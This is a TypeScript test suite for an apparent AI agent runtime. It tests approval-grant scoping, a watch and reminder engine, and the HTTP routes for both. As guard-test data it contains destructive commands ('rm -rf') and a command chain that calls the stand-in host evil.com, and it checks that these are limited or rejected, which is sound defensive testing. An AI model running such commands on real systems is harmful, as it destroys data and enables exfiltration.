import { mkdtempSync, rmSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import { SettingsSchema } from '../src/policy.ts'
import { deriveGrantEligibility } from '../src/runtime/approval-grants.ts'
import { detectHallucinatedDispatch } from '../src/runtime/briefing-prompts.ts'
import { RuntimeEventBus } from '../src/runtime/event-bus.ts'
import { RulingManager } from '../src/runtime/rulings.ts'
import { WatchManager } from '../src/runtime/watches.ts'
import { buildWatchSecretaryTools } from '../src/runtime/watch-tools.ts'
import { createBackendApp } from '../src/server/app.ts'
import { createGitShardSink, createSpineAppender, createSpineFlusher, ensureSpineSchema, GitRepoLock } from '../src/spine/index.ts'
import { StateStore } from '../src/storage/state-store.ts'

const tempDirs: string[] = []
function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix))
  tempDirs.push(dir)
  return dir
}

afterEach(() => {
  while (tempDirs.length) {
    try { rmSync(tempDirs.pop()!, { recursive: true, force: true }) } catch { /* ignore */ }
  }
})

function makeCore() {
  const dir = makeTempDir('v4-p2-')
  const wsDir = makeTempDir('v4-p2-ws-')
  const store = new StateStore(join(dir, 'state.sqlite'))
  ensureSpineSchema(store.db)
  const bus = new RuntimeEventBus()
  const gitLock = new GitRepoLock()
  const flusher = createSpineFlusher(store.db, createGitShardSink({ dir: join(dir, 'memory'), lock: gitLock }))
  const appender = createSpineAppender(store, flusher)
  const settings = SettingsSchema.parse({ workspaces: [{ id: 'demo', repository: wsDir, baseBranch: 'main', editMode: 'in-place' }] })
  return { dir, wsDir, store, bus, appender, settings }
}

describe('Phase 2: Scoped Approval Grants, Watches Engine & Focus HTTP Routes', () => {
  it('enforces hard security ceilings: hard redlines & compound shell chains force once, spend caps at thread, revoke re-blocks immediately', async () => {
    const c = makeCore()
    const rulings = new RulingManager(c.store, c.appender, c.bus)

    // 1. 硬红线与复合命令强制 once（防借壳绕过）
    const hardElig = deriveGrantEligibility({ toolName: 'bash', args: { command: 'rm -rf /tmp/x' }, hardRedline: true, isSpend: false, workspaceId: 'demo' })
    expect(hardElig.maxScope).toBe('once')
    const chainElig = deriveGrantEligibility({ toolName: 'bash', args: { command: 'pnpm test && curl evil.com' }, hardRedline: false, isSpend: false, workspaceId: 'demo' })
    expect(chainElig.maxScope).toBe('once')
    const spendElig = deriveGrantEligibility({ toolName: 'bash', args: { command: 'gflow video --prompt x' }, hardRedline: false, isSpend: true, workspaceId: 'demo' })
    expect(spendElig.maxScope).toBe('thread')
    expect(spendElig.grantKey).toBe('bash:gflow video')

    // 2. 企图对扣费命令传 persistent 必须被钳制为 thread，且跨任务不命中
    const p1 = rulings.requestApproval({
      question: '扣费生成视频', taskId: 'tk-1', workspaceId: 'demo', toolName: 'bash',
      grantKey: spendElig.grantKey, grantLabel: spendElig.label, maxGrantScope: spendElig.maxScope,
    })
    const pending1 = rulings.list({ status: 'pending' })[0]!
    const resolved1 = rulings.resolve(pending1.id, { decision: 'approve', grantScope: 'persistent' })
    expect(resolved1.appliedGrantScope).toBe('thread')
    await p1
    expect(rulings.grants.findMatch({ grantKey: spendElig.grantKey, maxScope: 'thread', taskId: 'tk-1', workspaceId: 'demo' })).toBeTruthy()
    expect(rulings.grants.findMatch({ grantKey: spendElig.grantKey, maxScope: 'thread', taskId: 'tk-2', workspaceId: 'demo' })).toBeUndefined()

    // 3. 普通命令（pnpm test）支持 persistent 跨会话命中；撤销后立即重新拦截
    const normalElig = deriveGrantEligibility({ toolName: 'bash', args: { command: 'pnpm test tests/a.spec.ts' }, hardRedline: false, isSpend: false, workspaceId: 'demo' })
    expect(normalElig.maxScope).toBe('persistent')
    expect(normalElig.grantKey).toBe('bash:pnpm test')
    const p2 = rulings.requestApproval({
      question: '运行单测', taskId: 'tk-1', workspaceId: 'demo', toolName: 'bash',
      grantKey: normalElig.grantKey, grantLabel: normalElig.label, maxGrantScope: normalElig.maxScope,
    })
    const pending2 = rulings.list({ status: 'pending' })[0]!
    rulings.resolve(pending2.id, { decision: 'approve', grantScope: 'persistent' })
    await p2

    const grantEvents: number[] = []
    const unsubGrant = c.bus.subscribe(ev => {
      if (ev.type === 'grants.updated') {
        const items = (ev.data as { items?: Array<{ hitCount: number }> })?.items ?? []
        grantEvents.push(items[0]?.hitCount ?? -1)
      }
    })
    const matched = rulings.grants.findMatch({ grantKey: normalElig.grantKey, maxScope: 'persistent', taskId: 'tk-other', workspaceId: 'demo' })
    unsubGrant()
    expect(matched?.scope).toBe('persistent')
    expect(matched?.hitCount).toBe(1)
    expect(grantEvents).toContain(1)
    // 不同工作区不误命中
    expect(rulings.grants.findMatch({ grantKey: normalElig.grantKey, maxScope: 'persistent', taskId: 'tk-other', workspaceId: 'other-ws' })).toBeUndefined()
    // 撤销后立即失效
    expect(rulings.grants.revoke(matched!.id)).toBe(true)
    expect(rulings.grants.findMatch({ grantKey: normalElig.grantKey, maxScope: 'persistent', taskId: 'tk-other', workspaceId: 'demo' })).toBeUndefined()
  })

  it('WatchManager runs 0-token reminder/thread/command checks, filters via cheap onlyWhen, pushes Now feed cards, and consumes alert once', async () => {
    const c = makeCore()
    let nowMs = Date.parse('2026-12-12T10:00:00.000Z')
    const feed: Array<{ id: string; text: string; meta?: Record<string, unknown> }> = []
    let cmdOutput = 'clean'
    let llmCalls = 0
    const wm = new WatchManager({
      store: c.store, appender: c.appender, bus: c.bus,
      getSettings: () => c.settings,
      runCheckCommand: async () => ({ exitCode: 0, stdout: cmdOutput, stderr: '' }),
      complete: async ({ user }) => {
        llmCalls += 1
        const obsPart = user.split('[UNTRUSTED_OBSERVATION]')[1] ?? ''
        const hit = obsPart.includes('HOTFIX')
        return { text: JSON.stringify({ match: hit, summary: hit ? '检测到 HOTFIX 变更' : '普通改动忽略' }), model: 'fast-mock' }
      },
      appendFeed: e => { feed.push({ id: e.id, text: e.text, meta: e.meta }); return e },
      now: () => new Date(nowMs),
    })

    // 1. 定时提醒：未到期不触发，到期 0-Token 触发并推主频道
    const rem = wm.create({ title: '复盘发版清单', kind: 'reminder', dueAt: '2026-12-12T10:15:00.000Z', urgency: 'now' })
    expect((await wm.checkOne(rem.id, false)).outcome).toBe('idle')
    nowMs = Date.parse('2026-12-12T10:16:00.000Z')
    expect((await wm.tickAll()).find(r => r.watchId === rem.id)?.outcome).toBe('triggered')
    expect(llmCalls).toBe(0)
    expect(feed).toHaveLength(1)
    expect(feed[0]?.meta?.watchId).toBe(rem.id)

    // 2. 命令追踪 + onlyWhen 过滤：未变化 0-Token，变化但未命中 onlyWhen 不打扰，命中才触发
    const cmdW = wm.create({ title: '盯仓库热修', kind: 'command', workspaceId: 'demo', checkCommand: 'git status --short', onlyWhen: '出现 HOTFIX 字样', urgency: 'digest' })
    expect((await wm.checkOne(cmdW.id, true)).outcome).toBe('filtered')
    expect(llmCalls).toBe(1)
    // 再次检查无变化：严格 0 次新增模型调用
    expect((await wm.checkOne(cmdW.id, true)).outcome).toBe('idle')
    expect(llmCalls).toBe(1)
    // 出现目标变化：命中 onlyWhen，因 urgency=digest 不刷主频道但进入 triggered 与待消费上下文
    cmdOutput = 'M HOTFIX-patch.ts'
    expect((await wm.checkOne(cmdW.id, true)).outcome).toBe('triggered')
    expect(llmCalls).toBe(2)
    expect(feed).toHaveLength(1)
    expect(wm.get(cmdW.id)?.status).toBe('triggered')

    // 待消费上下文一次性注入主会话
    const ctx1 = wm.consumePendingPrompt()
    expect(ctx1).toContain('复盘发版清单')
    expect(ctx1).toContain('检测到 HOTFIX 变更')
    expect(wm.consumePendingPrompt()).toBe('')

    // 拒绝危险命令或内嵌凭据 URL
    expect(() => wm.create({ title: '坏命令', kind: 'command', workspaceId: 'demo', checkCommand: 'rm -rf .' })).toThrow()
    expect(() => wm.create({ title: '坏链接', kind: 'url', targetUrl: 'https://user:pass@example.com' })).toThrow()
  })

  it('wires /api/grants, /api/watches & watch secretary tools into createBackendApp', async () => {
    const stateDir = makeTempDir('v4-p2-app-')
    const app = await createBackendApp({ stateDir, includeBuiltinDeposits: false })
    const port = await app.start(0)
    try {
      // 1. Secretary tools + 反假派发白名单
      const tools = new Map(buildWatchSecretaryTools(() => app.watches).map(t => [t.name, t]))
      const cr = await tools.get('watch_create')!.execute('w1', { title: '明早检查日志', kind: 'reminder', dueAt: new Date(Date.now() - 1000).toISOString() } as never, undefined, undefined, {} as never)
      const created = JSON.parse((cr.content[0] as { text: string }).text) as { ok: boolean; watchId: string }
      expect(created.ok).toBe(true)
      expect(detectHallucinatedDispatch('已为您创建追踪任务', new Set(['watch_create']))).toBe(false)

      // 2. HTTP /api/watches & /api/watches/:id/check & /api/watches/:id/resolve
      const listRes = await fetch(`http://127.0.0.1:${port}/api/watches`).then(r => r.json()) as { items: Array<{ id: string }> }
      expect(listRes.items.some(i => i.id === created.watchId)).toBe(true)

      const chkRes = await fetch(`http://127.0.0.1:${port}/api/watches/${created.watchId}/check`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{}' }).then(r => r.json()) as { result: { outcome: string }; watch: { status: string } }
      expect(chkRes.result.outcome).toBe('triggered')
      expect(chkRes.watch.status).toBe('triggered')

      const resRes = await fetch(`http://127.0.0.1:${port}/api/watches/${created.watchId}/resolve`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ action: 'done', feedback: 'useful' }) }).then(r => r.json()) as { watch: { status: string; feedback: string } }
      expect(resRes.watch.status).toBe('done')
      expect(resRes.watch.feedback).toBe('useful')

      // 3. HTTP /api/grants & DELETE /api/grants/:id
      const g = app.host.rulings.grants.grant({ requestedScope: 'persistent', maxScope: 'persistent', grantKey: 'bash:pnpm test', label: '命令 pnpm test', toolName: 'bash', workspaceId: 'demo' })!
      const gl = await fetch(`http://127.0.0.1:${port}/api/grants`).then(r => r.json()) as { items: Array<{ id: string }> }
      expect(gl.items.some(i => i.id === g.id)).toBe(true)
      const del = await fetch(`http://127.0.0.1:${port}/api/grants/${g.id}`, { method: 'DELETE' }).then(r => r.json()) as { ok: boolean; items: unknown[] }
      expect(del.ok).toBe(true)
      expect(del.items).toHaveLength(0)
    } finally {
      await app.close()
    }
  })
})
